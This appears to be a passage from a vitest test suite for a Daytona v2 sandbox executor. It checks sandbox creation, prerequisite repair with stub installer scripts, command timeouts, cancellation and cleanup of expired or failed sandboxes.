import { describe, it, expect, vi, beforeEach, afterEach } from "vitest";
import { spawnSync } from "node:child_process";
import { chmodSync, mkdtempSync, mkdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

const mockSandbox = {
  id: "sbx_test",
  state: "started" as string,
  exec: vi.fn(),
  process: { killAll: vi.fn(), start: vi.fn() },
  fs: { writeText: vi.fn(), readText: vi.fn() },
};

const mockV2 = {
  create: vi.fn(),
  delete: vi.fn(),
  get: vi.fn(),
};
const mockClose = vi.fn();

vi.mock("@daytona/sdk", () => ({
  // A function (not an arrow) so vitest 4 can construct it with `new`.
  Daytona: vi.fn(function Daytona() {
    return { v2: mockV2, close: mockClose };
  }),
}));

import { Daytona } from "@daytona/sdk";
import {
  AuthenticationError,
  BadRequestError,
  DaytonaError,
  FileNotFoundError,
  NotFoundError,
  SandboxNotRunningError,
  SandboxTerminalStateError,
} from "@daytona/sdk/v2";
import { DaytonaV2Executor, closeDaytonaV2Client } from "../daytona-v2.js";
import { DaytonaExecutor } from "../daytona.js";
import { createExecutor, daytonaApiVersion } from "../index.js";
import { SandboxRegistry } from "../registry.js";
import { createBashTool } from "../../tools/sandbox.js";
import {
  fenceExecutorToSession,
  markSessionDeleted,
  clearSessionDeleted,
} from "../deleted-session-fence.js";

const ok = (stdout = "") => ({ reason: "exited", exitCode: 0, stdout, stderr: "" });
const completed = (
  result: {
    reason: string;
    exitCode?: number;
    signal?: string;
    rawReason?: string;
    stdout?: string;
    stderr?: string;
  } = ok(),
) => ({
  wait: vi.fn().mockResolvedValue(result),
  logs: vi.fn().mockResolvedValue({
    items: [
      { channel: "stdout", data: result.stdout ?? "" },
      { channel: "stderr", data: result.stderr ?? "" },
    ],
    eof: true,
  }),
});
const deferred = <T>() => {
  let resolve!: (value: T) => void;
  const promise = new Promise<T>((done) => {
    resolve = done;
  });
  return { promise, resolve };
};

describe("DaytonaV2Executor", () => {
  beforeEach(async () => {
    vi.clearAllMocks();
    await closeDaytonaV2Client();
    mockSandbox.state = "started";
    mockV2.create.mockResolvedValue(mockSandbox);
    mockV2.delete.mockResolvedValue(undefined);
    mockSandbox.exec.mockResolvedValue(ok());
    mockSandbox.process.start.mockResolvedValue(completed());
    mockSandbox.process.killAll.mockResolvedValue([]);
  });

  afterEach(() => {
    vi.useRealTimers();
    vi.unstubAllEnvs();
  });

  describe("init()", () => {
    it("creates a fixed-shape sandbox from the default image with a delete-on-idle policy", async () => {
      await new DaytonaV2Executor({ sessionId: "sess-1" }).init();

      expect(mockV2.create).toHaveBeenCalledWith(
        "daytona-base",
        expect.objectContaining({
          labels: { "traceroot.session": "true", "traceroot.session_id": "sess-1" },
          resources: expect.objectContaining({ cpu: 1, cpuMax: 1, memory: 2, memoryMax: 2 }),
          lifecyclePolicy: expect.objectContaining({
            idleExpirySeconds: 900,
            onIdleTimeout: "delete",
            onTimeout: "delete",
          }),
        }),
      );
    });

    it("creates every sandbox, clone workers included, in the United States", async () => {
      await new DaytonaV2Executor({ sessionId: "sess-1" }).init();
      await new DaytonaV2Executor({ sessionId: "clone-1" }).init();
      expect(mockV2.create.mock.calls.map(([, options]) => options.region)).toEqual(["us", "us"]);
    });

    it("shares one creation between concurrent callers", async () => {
      const executor = new DaytonaV2Executor();
      await Promise.all([executor.init(), executor.init(), executor.init()]);
      expect(mockV2.create).toHaveBeenCalledTimes(1);
    });

    it("keeps staggered tools waiting until setup is complete", async () => {
      const setup = deferred<ReturnType<typeof ok>>();
      mockSandbox.exec.mockReturnValueOnce(setup.promise);
      const executor = new DaytonaV2Executor();
      const first = executor.init();
      await vi.waitFor(() => expect(mockSandbox.exec).toHaveBeenCalledTimes(1));
      expect(executor.isReady()).toBe(false);
      const second = (async () => {
        if (!executor.isReady()) await executor.init();
        await executor.exec("second-tool");
      })();
      await Promise.resolve();
      expect(mockSandbox.exec).toHaveBeenCalledTimes(1);
      setup.resolve(ok());
      await Promise.all([first, second]);
      expect(mockV2.create).toHaveBeenCalledTimes(1);
      expect(executor.isReady()).toBe(true);
    });

    it("does not create another sandbox when already ready", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      await executor.init();
      expect(mockV2.create).toHaveBeenCalledTimes(1);
    });

    it("bounds both setup commands", async () => {
      await new DaytonaV2Executor().init();
      expect(mockSandbox.exec.mock.calls[0][1].executionTimeoutSeconds).toBe(30);
      expect(mockSandbox.exec.mock.calls[1][1].executionTimeoutSeconds).toBe(300);
    });

    it("bootstraps without depending on bash or an existing workspace", async () => {
      await new DaytonaV2Executor().init();
      for (const [, options] of mockSandbox.exec.mock.calls) {
        expect(options.shell).toBe("sh");
        expect(options.cwd).toBeUndefined();
      }
    });

    it.each(["none", "bash", "python3", "git", "jq", "curl", "ca"])(
      "repairs an independently missing prerequisite: %s",
      async (missing) => {
        const fixture = mkdtempSync(join(tmpdir(), "daytona-tools-"));
        try {
          const bin = join(fixture, "bin");
          const cert = join(fixture, "ca.crt");
          const calls = join(fixture, "apt-calls");
          mkdirSync(bin);
          for (const name of ["bash", "python3", "git", "jq", "curl"]) {
            if (name !== missing) {
              writeFileSync(join(bin, name), "#!/bin/sh\nexit 0\n");
              chmodSync(join(bin, name), 0o755);
            }
          }
          if (missing !== "ca") writeFileSync(cert, "fixture-ca");
          writeFileSync(
            join(bin, "apt-get"),
            `#!/bin/sh
printf '%s\\n' "$*" >> "$APT_CALLS"
if [ "$1" = install ]; then
  for name in bash python3 git jq curl; do
    printf '#!/bin/sh\\nexit 0\\n' > "$TOOLS_BIN/$name"
    /bin/chmod +x "$TOOLS_BIN/$name"
  done
  printf fixture-ca > "$TOOLS_CA"
fi
`,
          );
          chmodSync(join(bin, "apt-get"), 0o755);
          mockSandbox.exec.mockImplementation(async (command: string) => {
            if (!command.includes("apt-get")) return ok();
            const result = spawnSync(
              "/bin/sh",
              ["-c", command.replaceAll("/etc/ssl/certs/ca-certificates.crt", cert)],
              {
                env: { PATH: bin, APT_CALLS: calls, TOOLS_BIN: bin, TOOLS_CA: cert },
                encoding: "utf8",
                timeout: 5_000,
              },
            );
            expect(result.error).toBeUndefined();
            return {
              reason: "exited",
              exitCode: result.status,
              stdout: result.stdout,
              stderr: result.stderr,
            };
          });
          const executor = new DaytonaV2Executor();
          await executor.init();
          expect(executor.isReady()).toBe(true);
          if (missing === "none") {
            expect(() => readFileSync(calls)).toThrow();
          } else {
            expect(readFileSync(calls, "utf8")).toMatch(/^update -qq\ninstall /);
          }
        } finally {
          rmSync(fixture, { recursive: true, force: true });
        }
      },
    );

    it("refuses readiness when installation succeeds but a prerequisite is still absent", async () => {
      const fixture = mkdtempSync(join(tmpdir(), "daytona-incomplete-tools-"));
      try {
        // The installer exits successfully without repairing anything.
        writeFileSync(join(fixture, "apt-get"), "#!/bin/sh\nexit 0\n");
        chmodSync(join(fixture, "apt-get"), 0o755);
        mockSandbox.exec.mockImplementation(async (command: string) => {
          if (!command.includes("apt-get")) return ok();
          const result = spawnSync("/bin/sh", ["-c", command], {
            env: { PATH: fixture },
            encoding: "utf8",
            timeout: 5_000,
          });
          return {
            reason: "exited",
            exitCode: result.status,
            stdout: result.stdout,
            stderr: result.stderr,
          };
        });
        const executor = new DaytonaV2Executor();
        await expect(executor.init()).rejects.toThrow(/setup failed/);
        expect(executor.isReady()).toBe(false);
        expect(mockV2.delete).toHaveBeenCalledTimes(1);
      } finally {
        rmSync(fixture, { recursive: true, force: true });
      }
    });

    it("deletes and throws when the sandbox did not start", async () => {
      mockSandbox.state = "starting";
      const executor = new DaytonaV2Executor();
      await expect(executor.init()).rejects.toThrow(/did not start/);
      expect(mockV2.delete).toHaveBeenCalledWith(mockSandbox, { timeoutSeconds: 5 });
      expect(executor.isReady()).toBe(false);
    });

    it("deletes the sandbox when a setup step fails, so the next call retries init", async () => {
      mockSandbox.exec.mockResolvedValueOnce({
        reason: "exited",
        exitCode: 1,
        stdout: "",
        stderr: "no space",
      });
      const executor = new DaytonaV2Executor();
      await expect(executor.init()).rejects.toThrow(/Sandbox setup failed.*no space/);
      expect(mockV2.delete).toHaveBeenCalledTimes(1);
      expect(executor.isReady()).toBe(false);
    });

    it("deletes the sandbox when a setup step throws", async () => {
      mockSandbox.exec.mockRejectedValueOnce(new Error("socket hang up"));
      const executor = new DaytonaV2Executor();
      await expect(executor.init()).rejects.toThrow(/Sandbox setup failed.*socket hang up/);
      expect(mockV2.delete).toHaveBeenCalledTimes(1);
      expect(executor.isReady()).toBe(false);
    });

    it("allows a fresh initialization after setup fails", async () => {
      mockSandbox.exec.mockRejectedValueOnce(new Error("setup refused"));
      const executor = new DaytonaV2Executor();
      await expect(executor.init()).rejects.toThrow(/setup failed/);
      await executor.init();
      expect(mockV2.create).toHaveBeenCalledTimes(2);
      expect(executor.isReady()).toBe(true);
    });

    it("shares one client across executors", async () => {
      await new DaytonaV2Executor().init();
      await new DaytonaV2Executor().init();
      expect(Daytona).toHaveBeenCalledTimes(1);
    });

    it.each(["", " \t\r\n"])("treats a blank environment key as unset: %j", async (key) => {
      vi.stubEnv("DAYTONA_API_KEY", key);
      await new DaytonaV2Executor().init();
      expect(vi.mocked(Daytona).mock.calls[0][0]!.apiKey).toBeUndefined();
    });

    it("retries with a new root client after namespace validation fails", async () => {
      vi.stubEnv("DAYTONA_API_KEY", "invalid");
      vi.mocked(Daytona).mockImplementationOnce(function () {
        return {
          get v2() {
            throw new Error("invalid credential configuration");
          },
          close: mockClose,
        } as unknown as Daytona;
      });
      const executor = new DaytonaV2Executor();
      await expect(executor.init()).rejects.toThrow("invalid credential configuration");
      expect(mockV2.create).not.toHaveBeenCalled();
      vi.stubEnv("DAYTONA_API_KEY", "corrected");
      await executor.init();
      expect(vi.mocked(Daytona).mock.calls.map(([config]) => config!.apiKey)).toEqual([
        "invalid",
        "corrected",
      ]);
      expect(executor.isReady()).toBe(true);
    });

    it("keeps the client's telemetry off and the SDK's own idle limit for uploads", async () => {
      await new DaytonaV2Executor().init();
      const options = vi.mocked(Daytona).mock.calls[0][0]!;
      expect(options.otelEnabled).toBe(false);
      expect(options.requestTimeoutSeconds).toBeUndefined();
    });
  });

  describe("exec()", () => {
    it.each(
      [undefined, 0, 600].flatMap((timeout) =>
        [false, true].map((signal) => ({ timeout, signal })),
      ),
    )(
      "preserves the bash tool timeout contract: $timeout, signal=$signal",
      async ({ timeout, signal }) => {
        const executor = new DaytonaV2Executor();
        const tool = createBashTool(executor);
        const handle = completed();
        mockSandbox.process.start.mockResolvedValueOnce(handle);
        await tool.execute(
          "command",
          { label: "pwd", command: "pwd", timeout },
          signal ? new AbortController().signal : undefined,
        );
        expect(mockSandbox.process.start.mock.lastCall![1]).toMatchObject({
          shell: "bash",
          cwd: "/workspace",
          executionTimeoutSeconds: timeout,
        });
        expect(handle.wait.mock.lastCall![0].timeoutSeconds).toBe(
          timeout ? timeout + 5 : undefined,
        );
        // Only the two setup commands use the SDK convenience method.
        expect(mockSandbox.exec).toHaveBeenCalledTimes(2);
      },
    );

    it("quarantines an ambiguous start before bounded deletion finishes", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      const deletion = deferred<void>();
      mockV2.delete.mockReturnValueOnce(deletion.promise);
      mockSandbox.process.start.mockRejectedValueOnce(new Error("response lost"));
      const call = executor.exec("mutate", { signal: new AbortController().signal });
      const rejected = expect(call).rejects.toThrow(/submission was not confirmed/);
      await vi.waitFor(() => expect(mockV2.delete).toHaveBeenCalledTimes(1));
      expect(executor.isReady()).toBe(false);
      await expect(executor.exec("later")).rejects.toThrow(/not initialized/);
      expect(mockSandbox.process.killAll).not.toHaveBeenCalled();
      deletion.resolve();
      await rejected;
    });

    it.each(
      [400, 413, 422, 429].flatMap((statusCode) =>
        [false, true].map((signal) => ({ statusCode, signal })),
      ),
    )(
      "keeps the sandbox when the server refuses a start with $statusCode, signal=$signal",
      async ({ statusCode, signal }) => {
        const executor = new DaytonaV2Executor();
        await executor.init();
        const refused = new DaytonaError("refused", {
          source: "DAYTONA_DAEMON",
          code: "PROCESS_START_FAILED",
          statusCode,
        });
        mockSandbox.process.start.mockRejectedValueOnce(refused);
        await expect(
          executor.exec("mutate", signal ? { signal: new AbortController().signal } : undefined),
        ).rejects.toBe(refused);
        expect(executor.isReady()).toBe(true);
        expect(mockV2.delete).not.toHaveBeenCalled();
      },
    );

    it("cleans a failed wait after an ordinary command started", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      const waitError = new DaytonaError("slow down", {
        source: "DAYTONA_API",
        code: "RATE_LIMITED",
        statusCode: 429,
      });
      mockSandbox.process.start.mockResolvedValueOnce({
        wait: vi.fn().mockRejectedValue(waitError),
      });
      mockSandbox.process.killAll.mockRejectedValueOnce(new Error("kill refused"));
      await expect(executor.exec("mutate")).rejects.toThrow(/cleanup was not confirmed/);
      expect(executor.isReady()).toBe(false);
      expect(mockV2.delete).toHaveBeenCalledTimes(1);
    });

    it("stops waiting for a submission that never answers", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      vi.useFakeTimers();
      mockSandbox.process.start.mockReturnValueOnce(new Promise(() => {}));
      const call = executor.exec("mutate", { signal: new AbortController().signal });
      const rejected = expect(call).rejects.toThrow(/submission was not confirmed/);
      await vi.advanceTimersByTimeAsync(10_000);
      await rejected;
      expect(mockV2.delete).toHaveBeenCalledTimes(1);
    });

    it("quarantines an uncertain ordinary-command outcome", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.process.start.mockRejectedValueOnce(new Error("response lost"));
      await expect(executor.exec("mutate")).rejects.toThrow(/submission was not confirmed/);
      expect(executor.isReady()).toBe(false);
      expect(mockV2.delete).toHaveBeenCalledTimes(1);
    });

    it.each([false, true])(
      "rejects invalid timeouts before command submission, signal=%s",
      async (cancellable) => {
        const executor = new DaytonaV2Executor();
        await executor.init();
        const setupCalls = mockSandbox.exec.mock.calls.length;
        for (const timeout of [-1, NaN, Infinity]) {
          await expect(
            executor.exec("never sent", {
              timeout,
              ...(cancellable ? { signal: new AbortController().signal } : {}),
            }),
          ).rejects.toThrow(/non-negative finite number/);
        }
        expect(executor.isReady()).toBe(true);
        expect(mockSandbox.exec).toHaveBeenCalledTimes(setupCalls);
        expect(mockSandbox.process.start).not.toHaveBeenCalled();
        expect(mockV2.delete).not.toHaveBeenCalled();
        expect(mockSandbox.process.killAll).not.toHaveBeenCalled();
      },
    );

    it.each([false, true])(
      "quarantines an accepted command with a malformed SDK response, signal=%s",
      async (cancellable) => {
        const executor = new DaytonaV2Executor();
        await executor.init();
        // The real SDK uses the same class/source for response decoding and
        // pre-request validation. It cannot prove that no process was started.
        const malformed = new BadRequestError("expected process response: cwd is required", {
          source: "SDK",
          code: "BAD_REQUEST",
          statusCode: 400,
        });
        mockSandbox.process.start.mockRejectedValueOnce(malformed);
        await expect(
          executor.exec(
            "mutate",
            cancellable ? { signal: new AbortController().signal } : undefined,
          ),
        ).rejects.toThrow(/was not confirmed/);
        expect(executor.isReady()).toBe(false);
        expect(mockV2.delete).toHaveBeenCalledTimes(1);
        await expect(executor.exec("later")).rejects.toThrow(/not initialized/);
      },
    );

    it("keeps stdout and stderr apart and passes env and the timeout to the server", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.process.start.mockResolvedValueOnce(
        completed({
          reason: "exited",
          exitCode: 7,
          stdout: "out\n",
          stderr: "err\n",
        }),
      );

      const result = await executor.exec("cmd", { timeout: 30, env: { TOKEN: "t" } });

      expect(result).toEqual({ stdout: "out\n", stderr: "err\n", code: 7 });
      expect(mockSandbox.process.start).toHaveBeenLastCalledWith(
        "cmd",
        expect.objectContaining({
          env: { TOKEN: "t" },
          executionTimeoutSeconds: 30,
          shell: "bash",
        }),
      );
    });

    it("reports a server-side timeout as exit 124 and keeps partial output", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.process.start.mockResolvedValueOnce(
        completed({
          reason: "timed_out",
          rawReason: "timed_out",
          signal: "KILL",
          stdout: "partial\n",
          stderr: "",
        }),
      );

      const result = await executor.exec("sleep 99", { timeout: 2 });

      expect(result.code).toBe(124);
      expect(result.stdout).toBe("partial\n");
      expect(result.stderr).toContain("timed out after 2s");
    });

    it("says when a signal killed the command", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.process.start.mockResolvedValueOnce(
        completed({
          reason: "signaled",
          signal: "KILL",
          stdout: "",
          stderr: "",
        }),
      );

      const result = await executor.exec("python3 big.py");

      expect(result).toEqual({ stdout: "", stderr: "Command killed by signal KILL", code: 137 });
    });

    it("kills the process by its tag when the caller aborts", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      const controller = new AbortController();
      mockSandbox.process.start.mockResolvedValueOnce({
        wait: vi.fn(async () => {
          controller.abort();
          controller.signal.throwIfAborted();
        }),
      });

      await expect(executor.exec("sleep 99", { signal: controller.signal })).rejects.toThrow(
        /abort/i,
      );

      const tag = mockSandbox.process.start.mock.lastCall![1].tag;
      expect(mockSandbox.process.killAll).toHaveBeenCalledWith({ tag, timeoutSeconds: 5 });
    });

    it("does not submit a command whose signal was already aborted", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      const controller = new AbortController();
      controller.abort(new Error("cancelled before submit"));
      await expect(executor.exec("sleep 99", { signal: controller.signal })).rejects.toThrow(
        "cancelled before submit",
      );
      expect(mockSandbox.process.start).not.toHaveBeenCalled();
    });

    it("kills a process accepted after cancellation during submission", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      const submitted = deferred<{ wait: ReturnType<typeof vi.fn> }>();
      mockSandbox.process.start.mockReturnValueOnce(submitted.promise);
      const controller = new AbortController();
      const call = executor.exec("sleep 99", { signal: controller.signal });
      const rejected = expect(call).rejects.toThrow("cancelled during submit");
      await vi.waitFor(() => expect(mockSandbox.process.start).toHaveBeenCalledTimes(1));
      controller.abort(new Error("cancelled during submit"));
      expect(mockSandbox.process.killAll).not.toHaveBeenCalled();
      const wait = vi.fn();
      submitted.resolve({ wait });
      await rejected;
      expect(wait).not.toHaveBeenCalled();
      expect(mockSandbox.process.killAll).toHaveBeenCalledTimes(1);
    });

    it.each([false, true])(
      "keeps output channels across paginated logs, signal=%s",
      async (signal) => {
        const executor = new DaytonaV2Executor();
        await executor.init();
        const logs = vi
          .fn()
          .mockResolvedValueOnce({
            items: [{ channel: "stdout", data: "out" }],
            nextCursor: "next",
            eof: false,
          })
          .mockResolvedValueOnce({ items: [{ channel: "stderr", data: "err" }], eof: true });
        mockSandbox.process.start.mockResolvedValueOnce({
          wait: vi.fn().mockResolvedValue({ reason: "exited", exitCode: 7 }),
          logs,
        });
        const result = await executor.exec("cmd", {
          signal: signal ? new AbortController().signal : undefined,
          timeout: 30,
          env: { TOKEN: "dummy" },
        });
        expect(result).toEqual({ stdout: "out", stderr: "err", code: 7 });
        expect(mockSandbox.process.start).toHaveBeenLastCalledWith(
          "cmd",
          expect.objectContaining({
            shell: "bash",
            executionTimeoutSeconds: 30,
            env: { TOKEN: "dummy" },
          }),
        );
        expect(logs).toHaveBeenLastCalledWith(expect.objectContaining({ cursor: "next" }));
        expect(mockSandbox.process.killAll).not.toHaveBeenCalled();
      },
    );

    it("discards the sandbox when cancellation cleanup fails", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.process.start.mockResolvedValueOnce({
        wait: vi.fn().mockRejectedValue(new Error("cancelled")),
      });
      mockSandbox.process.killAll.mockRejectedValueOnce(new Error("kill refused"));
      await expect(
        executor.exec("sleep 99", { signal: new AbortController().signal }),
      ).rejects.toThrow(/cleanup was not confirmed/);
      expect(executor.isReady()).toBe(false);
      expect(mockV2.delete).toHaveBeenCalledTimes(1);
    });

    it("stops a timed-out cancellable process before reading its partial output", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      const logs = vi.fn(async () => {
        expect(mockSandbox.process.killAll).toHaveBeenCalledTimes(1);
        return { items: [{ channel: "stdout", data: "partial" }], eof: true };
      });
      mockSandbox.process.start.mockResolvedValueOnce({
        wait: vi.fn().mockResolvedValue({ reason: "timed_out" }),
        logs,
      });
      const result = await executor.exec("sleep 99", {
        timeout: 2,
        signal: new AbortController().signal,
      });
      expect(result).toEqual({
        stdout: "partial",
        stderr: "Command timed out after 2s",
        code: 124,
      });
    });

    it("does not kill a process the server's own deadline already ended", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.process.start.mockResolvedValueOnce({
        wait: vi.fn().mockResolvedValue({ reason: "timed_out", rawReason: "timed_out" }),
        logs: vi.fn().mockResolvedValue({
          items: [{ channel: "stdout", data: "partial" }],
          eof: true,
        }),
      });
      const result = await executor.exec("sleep 99", {
        timeout: 2,
        signal: new AbortController().signal,
      });
      expect(result).toMatchObject({ code: 124, stdout: "partial" });
      expect(mockSandbox.process.killAll).not.toHaveBeenCalled();
      expect(executor.isReady()).toBe(true);
    });

    it.each(["timed_out", "exited", "signaled"])(
      "preserves the sandbox if logs fail after server-confirmed completion: %s",
      async (reason) => {
        const executor = new DaytonaV2Executor();
        await executor.init();
        const logError = new Error("logs unavailable");
        mockSandbox.process.start.mockResolvedValueOnce({
          wait: vi.fn().mockResolvedValue({ reason, rawReason: reason }),
          logs: vi.fn().mockRejectedValue(logError),
        });
        mockSandbox.process.killAll.mockRejectedValue(new Error("kill refused"));
        await expect(
          executor.exec("work", { timeout: 1, signal: new AbortController().signal }),
        ).rejects.toBe(logError);
        expect(mockSandbox.process.killAll).not.toHaveBeenCalled();
        expect(mockV2.delete).not.toHaveBeenCalled();
        expect(executor.isReady()).toBe(true);
      },
    );

    it.each([undefined, "future_reason"])(
      "quarantines an unrecognized completion if output and cleanup fail: %s",
      async (rawReason) => {
        const executor = new DaytonaV2Executor();
        await executor.init();
        mockSandbox.process.start.mockResolvedValueOnce({
          wait: vi.fn().mockResolvedValue({ reason: "unknown", rawReason }),
          logs: vi.fn().mockRejectedValue(new Error("logs unavailable")),
        });
        mockSandbox.process.killAll.mockRejectedValue(new Error("kill refused"));
        await expect(
          executor.exec("work", { signal: new AbortController().signal }),
        ).rejects.toThrow(/cleanup was not confirmed/);
        expect(mockSandbox.process.killAll).toHaveBeenCalledTimes(1);
        expect(mockV2.delete).toHaveBeenCalledTimes(1);
        expect(executor.isReady()).toBe(false);
      },
    );

    it.each([false, true])(
      "says when the sandbox dropped the start of the output, signal=%s",
      async (signal) => {
        const executor = new DaytonaV2Executor();
        await executor.init();
        mockSandbox.process.start.mockResolvedValueOnce({
          wait: vi.fn().mockResolvedValue({ reason: "exited", exitCode: 0 }),
          logs: vi.fn().mockResolvedValue({
            items: [{ channel: "stdout", data: "tail" }],
            eof: true,
            truncatedHead: true,
          }),
        });
        const result = await executor.exec(
          "cat big",
          signal ? { signal: new AbortController().signal } : undefined,
        );
        expect(result.stdout).toBe("tail");
        expect(result.stderr).toMatch(/dropped the start/);
        expect(result.truncatedHead).toBe(true);
      },
    );

    it.each([false, true])(
      "keeps the lost-output warning visible after truncating a large stderr, signal=%s",
      async (signal) => {
        const executor = new DaytonaV2Executor();
        await executor.init();
        mockSandbox.process.start.mockResolvedValueOnce({
          wait: vi.fn().mockResolvedValue({ reason: "exited", exitCode: 0 }),
          logs: vi.fn().mockResolvedValue({
            items: [{ channel: "stderr", data: "x".repeat(90_000) }],
            eof: true,
            truncatedHead: true,
          }),
        });
        const result = await createBashTool(executor).execute(
          "bash",
          { label: "Read logs", command: "work" },
          signal ? new AbortController().signal : undefined,
        );
        expect((result.content[0] as { text: string }).text).toContain("sandbox dropped the start");
      },
    );

    it("throws before init", async () => {
      await expect(new DaytonaV2Executor().exec("ls")).rejects.toThrow("Sandbox not initialized");
    });
  });

  describe("a sandbox the lifecycle policy deleted", () => {
    it("is forgotten, so the next tool call creates a new one", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.process.start.mockRejectedValueOnce(
        new NotFoundError("unknown sandbox", { statusCode: 404, code: "NOT_FOUND" }),
      );

      await expect(executor.exec("ls /workspace/traces")).rejects.toThrow(
        /expired after being idle/,
      );
      expect(executor.isReady()).toBe(false);

      await executor.init();
      expect(mockV2.create).toHaveBeenCalledTimes(2);
    });

    it("covers file reads too", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.fs.readText.mockRejectedValueOnce(
        new SandboxTerminalStateError("sandbox destroyed", { statusCode: 409, code: "CONFLICT" }),
      );

      await expect(executor.readFile("/workspace/notes/a")).rejects.toThrow(
        /expired after being idle/,
      );
      expect(executor.isReady()).toBe(false);
    });

    it("covers a stopped sandbox, reported through a file write", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.fs.writeText.mockRejectedValueOnce(
        new SandboxNotRunningError("sandbox is not running", {
          statusCode: 409,
          code: "SANDBOX_NOT_RUNNING",
        }),
      );
      await expect(executor.writeFile("/workspace/traces/a", "x")).rejects.toThrow(
        /expired after being idle/,
      );
      expect(executor.isReady()).toBe(false);
    });

    it("deletes a stopped sandbox once before replacing it", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.fs.writeText.mockRejectedValueOnce(
        new SandboxNotRunningError("stopped", { code: "SANDBOX_NOT_RUNNING", statusCode: 409 }),
      );
      await expect(executor.writeFile("file", "x")).rejects.toThrow(/expired/);
      expect(mockV2.delete).toHaveBeenCalledTimes(1);
      expect(mockV2.delete).toHaveBeenCalledWith(mockSandbox, { timeoutSeconds: 5 });
      const replacement = { ...mockSandbox, id: "replacement" };
      mockV2.create.mockResolvedValueOnce(replacement);
      await executor.init();
      expect(mockV2.create).toHaveBeenCalledTimes(2);
      await executor.destroy();
      expect(mockV2.delete).toHaveBeenCalledTimes(2);
      expect(mockV2.delete).toHaveBeenLastCalledWith(replacement, { timeoutSeconds: 5 });
    });

    it("bounds stopped-sandbox deletion and deduplicates concurrent destroy", async () => {
      vi.useFakeTimers();
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockV2.delete.mockReturnValueOnce(new Promise(() => {}));
      mockSandbox.fs.writeText.mockRejectedValueOnce(
        new SandboxNotRunningError("stopped", { code: "SANDBOX_NOT_RUNNING", statusCode: 409 }),
      );
      const rejected = expect(executor.writeFile("file", "x")).rejects.toThrow(/expired/);
      await vi.advanceTimersByTimeAsync(1);
      let destroyed = false;
      const destroy = executor.destroy().then(() => {
        destroyed = true;
      });
      await vi.advanceTimersByTimeAsync(1);
      expect(destroyed).toBe(false);
      await vi.advanceTimersByTimeAsync(5_000);
      await destroy;
      await rejected;
      expect(mockV2.delete).toHaveBeenCalledTimes(1);
    });

    it.each([false, true])(
      "joins a stopped handle's pending deletion during destroy (replacement: %s)",
      async (replace) => {
        vi.useFakeTimers();
        const executor = new DaytonaV2Executor();
        await executor.init();
        let finish!: () => void;
        mockV2.delete.mockReturnValueOnce(
          new Promise<void>((resolve) => {
            finish = resolve;
          }),
        );
        mockSandbox.fs.writeText.mockRejectedValueOnce(
          new SandboxNotRunningError("stopped", { code: "SANDBOX_NOT_RUNNING", statusCode: 409 }),
        );
        const write = expect(executor.writeFile("file", "x")).rejects.toThrow(/expired/);
        await vi.advanceTimersByTimeAsync(1);
        expect(mockV2.delete).toHaveBeenCalledTimes(1);
        if (replace) {
          mockV2.create.mockResolvedValueOnce({ ...mockSandbox, id: "replacement" });
          await executor.init();
        }
        let destroyed = false;
        const destruction = executor.destroy().then(() => {
          destroyed = true;
        });
        await vi.advanceTimersByTimeAsync(1);
        expect(destroyed).toBe(false);
        finish();
        await Promise.all([write, destruction]);
        expect(destroyed).toBe(true);
        expect(mockV2.delete).toHaveBeenCalledTimes(replace ? 2 : 1);
      },
    );

    it("does not request deletion for a confirmed missing sandbox", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.fs.writeText.mockRejectedValueOnce(
        new NotFoundError("missing", { code: "NOT_FOUND", statusCode: 404 }),
      );
      await expect(executor.writeFile("file", "x")).rejects.toThrow(/expired/);
      await executor.destroy();
      expect(mockV2.delete).not.toHaveBeenCalled();
    });

    describe("and Daytona has since forgotten, so its proxy answers 401", () => {
      const unauthorized = (source: "DAYTONA_PROXY" | "DAYTONA_API") =>
        new AuthenticationError("unauthorized", { statusCode: 401, code: "UNAUTHORIZED", source });
      const notFound = () =>
        new NotFoundError("unknown sandbox", {
          statusCode: 404,
          code: "NOT_FOUND",
          source: "DAYTONA_API",
        });

      it.each([
        ["no longer finds it", () => mockV2.get.mockRejectedValueOnce(notFound())],
        ["lists it as destroyed", () => mockV2.get.mockResolvedValueOnce({ state: "destroyed" })],
        ["lists it as failed", () => mockV2.get.mockResolvedValueOnce({ state: "error" })],
      ])("says it expired when the API %s", async (_, answer) => {
        const executor = new DaytonaV2Executor();
        await executor.init();
        mockSandbox.process.start.mockRejectedValueOnce(unauthorized("DAYTONA_PROXY"));
        answer();

        await expect(executor.exec("ls")).rejects.toThrow(/expired after being idle/);
        expect(mockV2.get).toHaveBeenCalledExactlyOnceWith("sbx_test");
        expect(executor.isReady()).toBe(false);

        await executor.init();
        await expect(executor.exec("ls")).resolves.toMatchObject({ code: 0 });
        expect(mockV2.create).toHaveBeenCalledTimes(2);
      });

      it.each([
        ["still runs it", () => mockV2.get.mockResolvedValueOnce({ state: "started" })],
        ["refuses too", () => mockV2.get.mockRejectedValueOnce(unauthorized("DAYTONA_API"))],
      ])("keeps the sandbox and the original error when the API %s", async (_, answer) => {
        const executor = new DaytonaV2Executor();
        await executor.init();
        const refused = unauthorized("DAYTONA_PROXY");
        mockSandbox.process.start.mockRejectedValueOnce(refused);
        answer();

        await expect(executor.exec("ls")).rejects.toBe(refused);
        expect(executor.isReady()).toBe(true);
